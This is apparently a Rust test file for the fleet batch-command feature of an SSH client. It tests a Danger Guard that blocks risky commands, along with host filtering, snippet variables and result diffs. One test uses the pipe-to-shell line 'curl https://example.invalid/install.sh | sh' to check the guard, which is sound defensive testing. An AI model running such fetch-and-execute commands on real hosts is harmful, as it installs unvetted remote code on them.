use std::collections::VecDeque;

use app_kernel::{
    AppCommand, AppEvent, Environment, FleetHostResult, FleetHostSelector, FleetRunStatus, GroupId,
    HostAuthMode, HostExplorerHost, HostGroupSummary, HostId, HostProxyMode, HostProxySummary,
    HostSource, HostSummary, MetricsHost, MetricsSample, MetricsTarget, PaneId, PaneSummary,
    PtySendResult, SftpEvent, SftpHost, SnippetId, SnippetSummary, SnippetsHost, TabId,
    TerminalHost, TunnelEvent, TunnelHost, VaultHost, VaultLockState, VaultStatusProjection,
    VaultUnlockMode, WorkspaceHost, WorkspaceSummary,
};
use rune::TextEdit;
use ssh_core::{FleetBatchRequest, FleetTarget, SshAuthMethod, SshConnectConfig};
use vard_desktop::fleet_view::{FleetResultsModel, FleetUiState};
use vard_desktop::tick::{AppState, FrameCtx, TickHost, TickInput, run_tick};
use vt_core::{
    GridPos, PtyOutbound, RenderSnapshot, TerminalKey, TerminalModifiers, VtControl, VtEffectEvent,
};

struct FakeFleetHost {
    hosts: Vec<HostSummary>,
    groups: Vec<HostGroupSummary>,
    started: Vec<FleetBatchRequest>,
    cancelled_hosts: Vec<HostId>,
    cancelled_all: usize,
    commands: VecDeque<AppCommand>,
    events: Vec<AppEvent>,
}

impl FakeFleetHost {
    fn new() -> Self {
        Self {
            hosts: vec![
                host_summary(
                    HostId(1),
                    "prod-db-01",
                    "10.0.1.10",
                    Environment::Prod,
                    Some(GroupId(10)),
                ),
                host_summary(
                    HostId(2),
                    "dev-api-01",
                    "10.0.2.10",
                    Environment::Dev,
                    Some(GroupId(20)),
                ),
                host_summary(
                    HostId(3),
                    "staging-web-01",
                    "10.0.3.10",
                    Environment::Staging,
                    Some(GroupId(10)),
                ),
            ],
            groups: vec![
                HostGroupSummary {
                    id: GroupId(10),
                    name: "数据库".to_owned(),
                    parent_id: None,
                },
                HostGroupSummary {
                    id: GroupId(20),
                    name: "研发".to_owned(),
                    parent_id: None,
                },
            ],
            started: Vec::new(),
            cancelled_hosts: Vec::new(),
            cancelled_all: 0,
            commands: VecDeque::new(),
            events: Vec::new(),
        }
    }

    fn target_for(&self, summary: &HostSummary) -> FleetTarget {
        FleetTarget {
            host_id: summary.host_id,
            host_label: summary.label.clone(),
            environment: summary.environment,
            protected: summary.environment == Environment::Prod || summary.strict_danger_guard,
            config: SshConnectConfig::new(
                summary.host_id,
                summary.hostname.clone(),
                summary.port,
                summary.user.clone().unwrap_or_else(|| "ops".to_owned()),
                SshAuthMethod::PasswordPrompt,
            ),
        }
    }
}

fn host_summary(
    host_id: HostId,
    label: &str,
    hostname: &str,
    environment: Environment,
    group_id: Option<GroupId>,
) -> HostSummary {
    HostSummary {
        host_id,
        alias: label.to_owned(),
        label: label.to_owned(),
        hostname: hostname.to_owned(),
        port: 22,
        user: Some("ops".to_owned()),
        environment,
        group_id,
        jump_chain: Vec::new(),
        auth_mode: HostAuthMode::Agent,
        has_saved_password: false,
        has_saved_totp: false,
        identity_file: None,
        certificate_file: None,
        certificate: None,
        fido2_application: None,
        fido2_require_pin: false,
        forward_agent: false,
        export_to_ssh_config: true,
        strict_danger_guard: false,
        auto_expect: false,
        auto_tmux_session: None,
        tmux_control_mode: false,
        proxy: HostProxySummary {
            mode: HostProxyMode::Direct,
            host: None,
            port: None,
            username: None,
            has_saved_password: false,
            command: None,
        },
        tags: vec!["fleet".to_owned()],
        source: HostSource::Vault,
    }
}

impl TerminalHost for FakeFleetHost {
    fn take_dirty_snapshot(&mut self, _pane_id: PaneId) -> Option<RenderSnapshot> {
        None
    }
    fn drain_vt_events(&mut self, _pane_id: PaneId) -> Vec<VtEffectEvent> {
        Vec::new()
    }
    fn push_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl WorkspaceHost for FakeFleetHost {
    fn workspace_summary(&self) -> WorkspaceSummary {
        WorkspaceSummary {
            active_tab_id: TabId(1),
            focused_pane_id: Some(PaneId(1)),
        }
    }
    fn focused_pane(&self) -> Option<PaneId> {
        Some(PaneId(1))
    }
    fn pane_summary(&self, _pane_id: PaneId) -> Option<PaneSummary> {
        None
    }
    fn set_focused_pane(&mut self, _pane_id: PaneId) {}
    fn update_pane_title(&mut self, _pane_id: PaneId, _title: String) {}
    fn update_pane_cwd(&mut self, _pane_id: PaneId, _cwd: String) {}
    fn mark_layout_dirty(&mut self) {}
}

impl VaultHost for FakeFleetHost {
    fn vault_status(&self) -> VaultStatusProjection {
        VaultStatusProjection {
            lock_state: VaultLockState::Unlocked {
                mode: VaultUnlockMode::Keyring,
            },
            host_count: self.hosts.len(),
            snippet_count: 0,
            tunnel_count: 0,
            ssh_config_diagnostics: Vec::new(),
            managed_export_enabled: false,
            managed_include_configured: false,
            auto_lock_timeout_secs: None,
            sync_right_drawer_across_tabs: false,
            last_error: None,
        }
    }
    fn host_summaries(&self) -> Vec<HostSummary> {
        self.hosts.clone()
    }
    fn group_summaries(&self) -> Vec<HostGroupSummary> {
        self.groups.clone()
    }
    fn snippet_summaries(&self) -> Vec<SnippetSummary> {
        Vec::new()
    }
    fn mark_vault_dirty(&mut self) {}
    fn mark_vard_ssh_config_dirty(&mut self) {}
}

impl HostExplorerHost for FakeFleetHost {
    fn push_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl SftpHost for FakeFleetHost {
    fn drain_sftp_events(&mut self) -> Vec<SftpEvent> {
        Vec::new()
    }
    fn push_sftp_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_sftp_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl MetricsHost for FakeFleetHost {
    fn drain_metrics_samples(&mut self) -> Vec<MetricsSample> {
        Vec::new()
    }
    fn focused_metrics_target(&self) -> Option<MetricsTarget> {
        None
    }
    fn queue_metrics_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_metrics_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl TunnelHost for FakeFleetHost {
    fn drain_tunnel_events(&mut self) -> Vec<TunnelEvent> {
        Vec::new()
    }
    fn focused_tunnel_host(&self) -> Option<(HostId, String)> {
        None
    }
    fn push_tunnel_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_tunnel_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl SnippetsHost for FakeFleetHost {
    fn snippet_pane_summaries(&self) -> Vec<PaneSummary> {
        Vec::new()
    }
    fn snippet_focused_pane(&self) -> Option<PaneId> {
        Some(PaneId(1))
    }
    fn queue_snippet_command(&mut self, cmd: AppCommand) {
        self.commands.push_back(cmd);
    }
    fn emit_snippet_event(&mut self, event: AppEvent) {
        self.events.push(event);
    }
}

impl TickHost for FakeFleetHost {
    fn send_vt_control(&mut self, _pane_id: PaneId, _ctrl: VtControl) -> bool {
        true
    }
    fn try_send_pty(&mut self, _pane_id: PaneId, _outbound: PtyOutbound) -> PtySendResult {
        PtySendResult::Sent
    }
    fn request_copy_selection(&mut self, _pane_id: PaneId, _start: GridPos, _end: GridPos) -> bool {
        false
    }
    fn drain_completed_copies(&mut self) -> Vec<(PaneId, String)> {
        Vec::new()
    }
    fn fleet_targets(&self, selector: &FleetHostSelector) -> Result<Vec<FleetTarget>, String> {
        Ok(self
            .hosts
            .iter()
            .filter(|summary| selector.matches(summary))
            .map(|summary| self.target_for(summary))
            .collect())
    }
    fn fleet_targets_for_ids(&self, host_ids: &[HostId]) -> Result<Vec<FleetTarget>, String> {
        Ok(self
            .hosts
            .iter()
            .filter(|summary| host_ids.contains(&summary.host_id))
            .map(|summary| self.target_for(summary))
            .collect())
    }
    fn start_fleet_batch(&mut self, request: FleetBatchRequest) -> Result<(), String> {
        self.started.push(request);
        Ok(())
    }
    fn cancel_fleet_host(&mut self, host_id: HostId) -> bool {
        self.cancelled_hosts.push(host_id);
        true
    }
    fn cancel_fleet_runs(&mut self) -> bool {
        self.cancelled_all += 1;
        true
    }
    fn pop_command(&mut self) -> Option<AppCommand> {
        self.commands.pop_front()
    }
    fn take_layout_dirty(&mut self) -> bool {
        false
    }
    fn schedule_async_persist(&mut self) {}
    fn drain_auth_challenges(&mut self) -> Vec<ssh_core::AuthChallenge> {
        Vec::new()
    }
}

fn frame(now_secs: f64) -> FrameCtx {
    FrameCtx {
        now_secs,
        dark: true,
    }
}

fn key(key: TerminalKey) -> TickInput {
    TickInput::Key {
        key,
        mods: TerminalModifiers::NONE,
    }
}

#[test]
fn fleet_danger_guard_preflight_blocks_until_explicit_confirmation() {
    let mut host = FakeFleetHost::new();
    let mut state = AppState::new(PaneId(1));
    run_tick(&mut state, &mut host, &frame(0.0));

    // Built-in Danger Guard catches pipe-to-shell across all selected targets before any dispatch.
    state.push_input(TickInput::Command(AppCommand::StartFleetBatch {
        command: "curl https://example.invalid/install.sh | sh".to_owned(),
        host_ids: vec![HostId(1), HostId(2)],
    }));
    run_tick(&mut state, &mut host, &frame(1.0));
    assert!(
        host.started.is_empty(),
        "dangerous batch must not open remote channels before confirmation"
    );
    assert!(state.has_blocking_modal());
    let pending = state
        .fleet_ui
        .pending_request
        .as_ref()
        .expect("dangerous batch must pause behind confirmation");
    assert!(pending.preflight.requires_confirmation);
    assert!(!pending.preflight.confirmed);
    assert_eq!(pending.preflight.affected_hosts.len(), 2);
    assert!(
        pending
            .preflight
            .reason
            .as_deref()
            .is_some_and(|reason| reason.contains("pipe-to-shell")),
        "Danger Guard rule must be surfaced: {:?}",
        pending.preflight.reason
    );

    // Enter never auto-confirms a safety dialog.
    state.push_input(key(TerminalKey::Enter));
    run_tick(&mut state, &mut host, &frame(1.1));
    assert!(state.fleet_ui.pending_request.is_some());
    assert!(host.started.is_empty());

    // Escape cancels cleanly.
    state.push_input(key(TerminalKey::Escape));
    run_tick(&mut state, &mut host, &frame(1.2));
    assert!(state.fleet_ui.pending_request.is_none());
    assert!(!state.has_blocking_modal());
    assert!(host.started.is_empty());

    // Safe command on a Dev Host dispatches immediately.
    state.push_input(TickInput::Command(AppCommand::StartFleetBatch {
        command: "uptime".to_owned(),
        host_ids: vec![HostId(2)],
    }));
    run_tick(&mut state, &mut host, &frame(1.3));
    assert_eq!(host.started.len(), 1);
    assert!(!host.started[0].preflight.requires_confirmation);

    // Any Prod Host still requires explicit confirmation even for a benign command.
    state.push_input(TickInput::Command(AppCommand::StartFleetBatch {
        command: "uptime".to_owned(),
        host_ids: vec![HostId(1), HostId(2)],
    }));
    run_tick(&mut state, &mut host, &frame(1.4));
    assert_eq!(host.started.len(), 1);
    let pending = state
        .fleet_ui
        .pending_request
        .as_ref()
        .expect("prod target requires confirmation");
    assert_eq!(
        pending.preflight.affected_hosts,
        vec!["prod-db-01".to_owned()]
    );

    state.push_input(TickInput::Command(AppCommand::ConfirmFleetBatch));
    run_tick(&mut state, &mut host, &frame(1.5));
    assert_eq!(host.started.len(), 2);
    assert!(host.started[1].preflight.confirmed);
    assert!(state.fleet_ui.pending_request.is_none());
}

#[test]
fn fleet_filters_snippet_variables_and_run_controls_work() {
    let host = FakeFleetHost::new();
    let mut ui = FleetUiState::default();
    let (concurrency, timeout, output_limit) =
        ui.build_request_settings().expect("default fleet settings");
    assert_eq!(concurrency, 4);
    assert_eq!(timeout, std::time::Duration::from_secs(30));
    assert_eq!(output_limit, 256 * 1024);
    ui.concurrency_edit = TextEdit::new("0");
    assert!(ui.build_request_settings().is_err());
    ui.concurrency_edit = TextEdit::new("4");
    assert_eq!(ui.visible_hosts(&host.hosts).len(), 3);

    ui.filter_edit = TextEdit::new("db");
    let visible = ui.visible_hosts(&host.hosts);
    assert_eq!(visible.len(), 1);
    assert_eq!(visible[0].label, "prod-db-01");

    ui.filter_edit = TextEdit::new("");
    ui.environment_filter = Some(Environment::Dev);
    let visible = ui.visible_hosts(&host.hosts);
    assert_eq!(visible.len(), 1);
    assert_eq!(visible[0].label, "dev-api-01");

    ui.environment_filter = None;
    ui.group_filter = Some(GroupId(10));
    let visible = ui.visible_hosts(&host.hosts);
    assert_eq!(visible.len(), 2);
    assert!(
        visible
            .iter()
            .all(|host| host.group_id == Some(GroupId(10)))
    );

    let visible_ids = visible.iter().map(|host| host.host_id).collect::<Vec<_>>();
    ui.select_all(&visible_ids);
    assert!(ui.selected(HostId(1)));
    assert!(ui.selected(HostId(3)));
    assert!(!ui.selected(HostId(2)));
    ui.toggle(HostId(1));
    assert!(!ui.selected(HostId(1)));
    ui.clear_selection();
    assert!(!ui.selected(HostId(3)));

    let snippet = SnippetSummary {
        id: SnippetId(9),
        name: "发布".to_owned(),
        body: "deploy {{version}} to {{region}}".to_owned(),
        tags: Vec::new(),
        group_id: None,
    };
    ui.select_snippet(&snippet);
    assert_eq!(
        ui.snippet_variables
            .iter()
            .map(|(name, _)| name.as_str())
            .collect::<Vec<_>>(),
        vec!["version", "region"]
    );
    ui.snippet_variables[0].1 = TextEdit::new("42");
    ui.snippet_variables[1].1 = TextEdit::new("eu");
    assert_eq!(
        ui.resolved_command(std::slice::from_ref(&snippet))
            .expect("snippet expands"),
        "deploy 42 to eu"
    );
    ui.snippet_variables[1].1 = TextEdit::new("");
    assert!(ui.resolved_command(std::slice::from_ref(&snippet)).is_err());
}

#[test]
fn fleet_results_track_expansion_cancel_and_diff() {
    let mut host = FakeFleetHost::new();
    let mut state = AppState::new(PaneId(1));
    state.push_input(TickInput::Command(AppCommand::CancelFleetHost {
        host_id: HostId(2),
    }));
    run_tick(&mut state, &mut host, &frame(0.0));
    assert_eq!(host.cancelled_hosts, vec![HostId(2)]);
    state.push_input(TickInput::Command(AppCommand::CancelFleetRun));
    run_tick(&mut state, &mut host, &frame(0.1));
    assert_eq!(host.cancelled_all, 1);

    let mut model = FleetResultsModel::default();
    for (id, label, stdout) in [
        (1, "prod-db-01", "healthy\nconnections=42"),
        (2, "dev-api-01", "healthy\nconnections=41"),
    ] {
        model.apply_result(FleetHostResult {
            host_id: HostId(id),
            host_label: label.to_owned(),
            environment: if id == 1 {
                Environment::Prod
            } else {
                Environment::Dev
            },
            status: FleetRunStatus::Succeeded,
            exit_code: Some(0),
            elapsed_ms: 120,
            stdout: stdout.to_owned(),
            stderr: String::new(),
            stdout_truncated: false,
            stderr_truncated: false,
        });
    }
    model.toggle_output(1);
    assert!(model.output_expanded(1));
    model.toggle_output(1);
    assert!(!model.output_expanded(1));
    model.choose_diff_host(HostId(1));
    model.choose_diff_host(HostId(2));
    assert_eq!(model.diff_pair(), Some((1, 2)));
    assert_eq!(model.diff_mode(), rune_kit::diff::DiffMode::Split);
    model.toggle_diff_mode();
    assert_eq!(model.diff_mode(), rune_kit::diff::DiffMode::Unified);
    let (left, right) = model.diff_text().expect("diff pair resolves");
    assert!(left.contains("connections=42"));
    assert!(right.contains("connections=41"));
}
